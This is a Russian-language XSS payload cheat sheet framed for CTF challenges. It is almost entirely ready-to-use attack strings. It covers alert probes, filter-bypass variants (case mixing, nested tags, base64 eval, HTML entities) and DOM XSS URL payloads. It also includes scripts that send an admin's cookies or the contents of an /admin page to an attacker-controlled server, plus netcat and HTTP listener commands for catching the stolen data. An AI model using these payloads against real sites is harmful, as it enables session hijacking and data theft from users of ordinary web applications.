# XSS — готовые строки

> В CTF XSS обычно нужен, чтобы украсть cookie/флаг у «бота-админа», который открывает твою ссылку. Проверь, куда попадает твой ввод (в HTML, атрибут, JS, URL).

## Проверка (всплывёт alert — значит исполняется)
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>
'><img src=x onerror=alert(1)>
javascript:alert(1)
<body onload=alert(1)>
<iframe src="javascript:alert(1)">
```

## Если фильтруют теги/скобки
```html
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<svg><animate onbegin=alert(1)>
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
<marquee onstart=alert(1)>
<x onclick=alert(1)>click
"onmouseover="alert(1)                 (внутри атрибута)
'-alert(1)-'                            (внутри JS-строки)
</script><script>alert(1)</script>     (выход из <script>)
```

## Обход фильтров
```html
<ScRiPt>alert(1)</ScRiPt>              регистр
<scr<script>ipt>alert(1)</scr</script>ipt>   вложенный тег
<img src=x onerror=alert`1`>           без скобок
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>   base64: alert(1)
<svg onload=alert&#40;1&#41;>           html-entity
<a href="jAvAsCrIpT:alert(1)">x</a>
```

## Украсть cookie админа (замени на свой сервер)
```html
<script>fetch('https://ТВОЙ_СЕРВЕР/?c='+document.cookie)</script>
<script>new Image().src='https://ТВОЙ_СЕРВЕР/?c='+document.cookie</script>
<script>location='https://ТВОЙ_СЕРВЕР/?c='+btoa(document.cookie)</script>
<img src=x onerror="fetch('https://ТВОЙ_СЕРВЕР/?c='+document.cookie)">
```
Сервер-приёмник (видно, что прилетело):
```bash
python3 -m http.server 8000          # смотри в логи
# или с заголовками:
while true; do nc -lvnp 8000; done
# публичный адрес без своего VPS: ngrok / webhook.site / requestbin
```
Если `HttpOnly` — cookie не украсть, тогда тащи содержимое страницы:
```html
<script>fetch('/admin').then(r=>r.text()).then(t=>fetch('https://ТВОЙ_СЕРВЕР/?d='+btoa(t)))</script>
```

## DOM XSS (ищи в JS-коде страницы)
Опасные места: `innerHTML`, `document.write`, `eval`, `location.hash`, `postMessage`.
```
http://TARGET/#<img src=x onerror=alert(1)>
http://TARGET/?name=<img src=x onerror=alert(1)>
```

Справочник: `05_REPOS/PayloadsAllTheThings/XSS Injection/`
